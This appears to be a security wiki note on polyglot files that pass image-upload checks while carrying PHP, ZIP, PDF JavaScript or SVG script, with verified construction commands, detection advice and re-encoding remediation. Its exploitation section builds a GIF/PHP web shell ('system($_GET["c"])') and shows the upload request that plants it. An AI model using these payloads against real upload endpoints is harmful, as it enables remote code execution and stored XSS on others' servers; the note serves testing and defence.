# Polyglot Files

A polyglot file is a single byte stream that is simultaneously a valid instance of two or more file formats, letting one upload satisfy a content-based validator as an image while a different consumer interprets the same bytes as executable code.

---

## Overview

Magic-byte validation reads the front of a file and trusts the rest. A polyglot is the direct answer to that: put a real format signature at the front so the validator is satisfied, and put the payload somewhere the *other* consumer will find it. The validator and the executor read the same bytes and reach different conclusions, and both are correct — the file genuinely is both things.

This distinguishes a polyglot from a plain renamed script. A `.php` renamed to `.jpg` fails the moment anything reads its bytes. A GIF/PHP polyglot passes `file`, `finfo`, `mime_content_type`, and even `getimagesize`, because it is a structurally valid GIF that also happens to be a structurally valid PHP script. The formats tolerate each other's bytes.

Three properties of file formats make this possible:

- **Header-anchored formats** (GIF, JPEG, PNG, PDF within a tolerance) are recognised by bytes at or near the start. Whatever follows the structure they require is ignored by their parser, so a payload appended after a complete image is invisible to the image parser and fully present for a byte-executor like a PHP engine.
- **Comment and metadata containers** (JPEG `COM`/`APPn` segments, PNG `tEXt` chunks, PDF object streams, EXIF fields) are designed to hold arbitrary bytes *inside* the valid structure, so a payload placed there survives strict structural validation.
- **Trailer-tolerant formats** — ZIP, and therefore JAR/APK/DOCX/PPTX — are recognised from the *end* of the file (the central directory), so a ZIP can be concatenated after an image and both parsers find their own format in the same file. This is the classic GIFAR.

The single most important fact about polyglots for a defender: **they are defeated by re-encoding, not by inspection.** Every construction below is verified in this note to survive `file`/`finfo`/`getimagesize` and to be destroyed by a re-encode. That asymmetry is the whole remediation.

> [!warning] Authorized testing only
> A polyglot's only purpose in an upload context is to smuggle code or markup past a content check. Build and upload them only against systems you own or are explicitly authorized in writing to test, use the least capable payload that proves the point, and remove every artefact when finished.

---

## How It Works

### The appended-payload polyglot (GIF/PHP)

The minimal case: a valid GIF header, then PHP. `GIF89a;` is a complete-enough GIF logical screen descriptor for the common validators, and everything after it is emitted as literal output by the PHP engine before it reaches the `<?php` tag.

```bash
printf 'GIF89a;' > shell.php.gif
printf '<?php echo "EXEC-OK\\n"; ?>\n' >> shell.php.gif
```

Verified on this host (PHP 8.4.22, file 5.47, ImageMagick 7.1.2):

```text
file shell.php.gif        -> GIF image data, version 89a
finfo/mime_content_type   -> image/gif
getimagesize()["mime"]    -> image/gif
php shell.php.gif         -> GIF89a;EXEC-OK
```

`getimagesize()` is worth dwelling on, because it is routinely recommended as the "secure" check: it parses the header and *returns dimensions*, so validators trust it more than a raw signature match. It reads the bytes after `GIF89a` as the screen descriptor and reports whatever dimensions they encode — for a payload-carrying file that is often an absurd size like `15419 x 28735`. It has confirmed the file is an image. The file is a PHP script.

The stronger variant starts from a **real** image so the file survives parsers that do more than glance at the header:

```bash
magick -size 1x1 xc:red real.gif       # a genuine 1x1 GIF
cat real.gif > app.gif
printf '<?php echo "APPEND-OK"; ?>' >> app.gif
```

Verified: `getimagesize("app.gif")` returns a real `1 x 1`, and executing the bytes as PHP prints `APPEND-OK`. The GIF parser stops at the trailer byte and never sees the payload; the PHP parser skips the image bytes as literal output and runs the tag.

### The metadata-segment polyglot (JPEG COM)

Appending after the image is the crude approach; embedding *inside* a structural container is stealthier and survives some structural validators. JPEG defines a comment marker `0xFFFE` followed by a two-byte length, holding arbitrary bytes that every JPEG decoder skips:

```python
# Insert a COM segment carrying a payload immediately after SOI (0xFFD8)
p = open('real.jpg', 'rb').read()
payload = b'<?php echo "JPEG-COM-OK"; ?>'
com = b'\xff\xfe' + (len(payload) + 2).to_bytes(2, 'big') + payload
open('com.jpg', 'wb').write(p[:2] + com + p[2:])
```

Verified: `identify com.jpg` reports a clean `JPEG 32x32`, `getimagesize` returns `image/jpeg`, and the payload string is present in the bytes. The payload lives inside a legal JPEG structure, so a validator that fully parses the JPEG still passes it.

Whether this reaches a *PHP* executor is a separate question — the raw bytes are executable-as-PHP the same way the GIF is, but the COM segment matters more for parser-level attacks (an XML or script consumer that reads metadata) than for a naked PHP include. For the PHP-include route the appended-payload form is simpler and equally effective.

### The trailer polyglot (GIFAR / image+ZIP)

ZIP's structure is anchored at the *end* of the file — a reader locates the end-of-central-directory record by scanning backward from the tail. That means a ZIP can be concatenated after a complete image and both formats are simultaneously valid:

```bash
cat real.gif inner.zip > gifzip.gif
```

Verified: `file gifzip.gif` reports `GIF image data`, `getimagesize` reports `image/gif`, and `unzip -l gifzip.gif` lists the archive contents. Historically this "GIFAR" (GIF + JAR) let an image pass an avatar upload and then be loaded by a Java applet's class loader as a JAR from the site's own origin. The applet vector is dead, but the construction still matters wherever an uploaded file is later handed to a ZIP-family reader — a JAR loader, an Office/OpenXML parser, an APK tool — because the same file is an innocuous image to the upload filter and a live archive to the downstream consumer. From there the risk is [[Archive-Extraction-Attacks]].

### The PDF/JavaScript polyglot

PDF is unusually forgiving about where its header sits — many readers accept `%PDF-` within roughly the first kilobyte rather than strictly at offset zero — and it is a scripting container: a PDF can carry JavaScript in an `/OpenAction` that runs on open in a reader that honours document JS. That yields two distinct polyglot ideas:

- **PDF-as-image-passer**: a file whose leading bytes satisfy an image check but whose body is a valid PDF, so an application that stores "images" ends up hosting a script-bearing PDF that executes when a victim opens it from the application origin.
- **PDF/HTML or PDF/JS dual-parse**: a single file served with the wrong `Content-Type`, or sniffed by the browser, that renders as HTML (stored XSS) in one path and as a PDF in another.

The PDF JavaScript engine is a reader feature (Adobe Reader's, historically; most browser viewers restrict or disable it), so the payload's reach depends entirely on which viewer opens it — state the target reader when you report one, because "PDF with JS" means nothing without it.

### Why the same trick threatens XSS, not just RCE

A polyglot that is valid as both an image and **HTML/SVG** is the stored-XSS form. SVG is XML, XML can contain `<script>`, and a browser asked to render an `image/svg+xml` from your origin will run it. A GIF-header/HTML-body file served with content sniffing enabled is the same idea against older or misconfigured browsers. This is why [[Cross-Site-Scripting(XSS)]] and [[Image-and-Document-Parser-Attacks]] (for SVG specifically) are the sibling outcomes, not only code execution.

---

## Finding It

Polyglots are the tool you reach for *after* [[Upload-Filter-Bypass]] has told you the binding control is content-based. The workflow:

1. **Confirm the check is on content.** Send non-image bytes under an allowed name and header. If rejected, the server reads the file. If a bare `GIF89a;` prefix then passes, it is a signature check and a polyglot will beat it.
2. **Escalate from header to real image.** If the signature-only polyglot is rejected but a genuine image with an appended payload passes, the validator parses more than the header — use the real-image-plus-append or metadata-segment form.
3. **Test whether re-encoding is happening.** Upload a real image with a known appended marker, retrieve the stored file, and check whether the marker survived. If it is gone, the server re-encodes and the polyglot route is closed — pivot to [[Server-Config-File-Upload]], to the parser itself via [[Image-and-Document-Parser-Attacks]], or to filename handling.
4. **Identify the second consumer.** A polyglot is only useful if something reads it as the other format. For RCE that is a PHP include or an executing directory; for XSS it is a browser rendering it from your origin; for archive attacks it is a downstream ZIP reader. If the file is only ever served as a downloaded attachment with `nosniff`, the polyglot has no second consumer and no impact.

Retrieve-and-diff is the core measurement. Keep the exact bytes you uploaded and compare against what the server serves back:

```bash
curl -s https://target.example/uploads/<stored-name> -o got.bin
cmp app.gif got.bin && echo "byte-identical: not re-encoded, polyglot survives" \
                    || echo "modified server-side: likely re-encoded"
```

---

## Exploitation

Against a content-checking upload on Debian-style Apache where `.phtml` is handled, a real-image polyglot with an executing extension:

```bash
magick -size 1x1 xc:red real.gif
cat real.gif > avatar.phtml
printf '<?php system($_GET["c"]); ?>' >> avatar.phtml
```

```http
POST /upload.php HTTP/1.1
Host: target.example
Content-Type: multipart/form-data; boundary=----b

------b
Content-Disposition: form-data; name="avatar"; filename="avatar.phtml"
Content-Type: image/gif

GIF87a...<binary image bytes>...<?php system($_GET["c"]); ?>
------b--
```

`finfo` and `getimagesize` both see a valid GIF; the handler regex matches `.phtml`; fetching `/uploads/avatar.phtml?c=id` runs the command. The image bytes are emitted as literal output before the command result.

Where the extension must be an image type but the file is later **included** rather than served (the upload directory does not execute), the same polyglot is reached through [[Local-File-Inclusion-to-Remote-Code-Execution-Techniques]] — the image passes the upload filter, and the LFI sink executes the embedded PHP regardless of the `.gif` extension.

For the stored-XSS outcome, the polyglot is image-plus-SVG or image-plus-HTML and the "exploitation" step is a victim's browser rendering it from your origin; that construction and its parser nuances belong to [[Image-and-Document-Parser-Attacks]].

---

## Impact

| Aspect | Detail |
| --- | --- |
| Remote code execution | An image-valid file with an executable extension, or reached through an inclusion sink, runs as server-side code |
| Stored XSS | An image/SVG or image/HTML polyglot served from the application origin executes script in victims' sessions |
| Filter bypass as a primitive | The polyglot defeats the content check; the *impact* is whatever the second consumer does — it is an enabler, not an end |
| Downstream archive attack | An image/ZIP polyglot handed to a ZIP-family reader becomes [[Archive-Extraction-Attacks]] |
| Client-side code execution | A PDF/JS polyglot opened in a reader that honours document JavaScript runs in that reader's context |
| Content-type confusion | A single file interpreted as different types by different consumers undermines any control that assumes one file is one format |

---

## Detection

- **Structure-after-structure.** A file that is a complete, valid image *and* has significant bytes after the image's logical end is the appended-polyglot signature. Length far exceeding what the reported dimensions justify, or recognisable trailing markers (`<?php`, `PK\x03\x04`, `%PDF`), are cheap to detect server-side at store time.
- **Format count.** Run the stored file through a multi-format identifier and flag anything that matches more than one format — a file that is both a valid GIF and a valid ZIP is not a legitimate upload.
- **Payload signatures in image metadata.** Scan `COM`/`APPn`/`tEXt`/EXIF fields for script markers. Legitimate metadata does not contain `<?php` or `<script>`.
- **Declared-versus-derived extension mismatch downstream.** If a file stored as an image is later opened by a ZIP or script consumer, that pairing is itself suspicious and worth logging.
- **The re-encode differential.** If your pipeline re-encodes, a served file that is byte-identical to what was uploaded means the re-encode was skipped for that path — a gap worth alerting on.
- Detection here is a backstop. The reliable control is not to detect polyglots but to destroy them, below.

---

## Remediation

1. **Re-encode every uploaded image; never merely inspect it.** This is the control. Decode the pixels and write a fresh file with your own encoder — the output bytes are generated, not copied, so appended payloads, metadata payloads, and format-boundary tricks cannot survive. Verified on this host against every construction above:

   ```bash
   magick app.gif   -strip re.gif       # GIF/PHP append   -> payload gone
   magick com.jpg   -strip com_re.jpg   # JPEG COM segment -> payload gone
   magick real.jpg  -strip exif_re.jpg  # EXIF-embedded    -> payload gone
   ```

   In each case the re-encoded output no longer contains the marker string, while the original did. `-strip` additionally removes metadata segments so nothing rides along in a comment field.

2. **Strip metadata explicitly** (`-strip`, or `Imagick::stripImage()`) so the comment/EXIF route is closed even for formats you pass through.

3. **Assign the extension and MIME type yourself** from the *decoded* format, never from the filename or the declared header, so an image/ZIP polyglot cannot later be handed to a ZIP reader under an image extension.

4. **Store outside the web root and serve through a gated script** that sets an explicit `Content-Type`, `Content-Disposition: attachment` where appropriate, and `X-Content-Type-Options: nosniff` always — the last removes the browser's content-sniffing path that turns an image/HTML polyglot into XSS.

5. **Serve user content from a separate origin** so even a successful image/SVG polyglot executes in a domain with no sessions and no trust.

6. **Treat the re-encoder as attack surface.** ImageMagick and Ghostscript are themselves parsers reached by untrusted input; run them under a restrictive policy and keep them patched — see [[Image-and-Document-Parser-Attacks]] for the specific delegate and coder policy.

The control is structural: a decode-and-re-encode step makes the two-formats-in-one-file property impossible to preserve, because there is no longer a single byte stream carried from input to output.

---

## References

- [OWASP Cheat Sheet Series — File Upload Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html)
- [PortSwigger Web Security Academy — File upload vulnerabilities](https://portswigger.net/web-security/file-upload)
- [ISO/IEC 10918-1 (JPEG) — marker segments including COM (0xFFFE)](https://www.iso.org/standard/18902.html)
- [W3C — GIF89a specification (Graphics Interchange Format)](https://www.w3.org/Graphics/GIF/spec-gif89a.txt)
- [PDF Association — ISO 32000 (PDF) overview](https://pdfa.org/resource/iso-32000-pdf/)
- [PHP Manual — getimagesize](https://www.php.net/manual/en/function.getimagesize.php)

---

## Related

- [[Upload-Filter-Bypass]] — the layer analysis that tells you when a polyglot is the right tool; magic-byte checks are its last row.
- [[Image-and-Document-Parser-Attacks]] — SVG-as-XSS/XXE and the parser exploits that a metadata-segment polyglot can carry, plus the re-encoder as attack surface.
- [[Archive-Extraction-Attacks]] — where an image/ZIP polyglot leads once a downstream reader opens it.
- [[Server-Config-File-Upload]] — the alternative when the server re-encodes and the polyglot route is closed.
- [[Local-File-Inclusion-to-Remote-Code-Execution-Techniques]] — executing an image-extension polyglot through an inclusion sink.
- [[Cross-Site-Scripting(XSS)]] — the stored-XSS outcome of an image/HTML or image/SVG polyglot.
- [[File-Upload-Vulnerabilities]] — the module hub and attack-surface index.
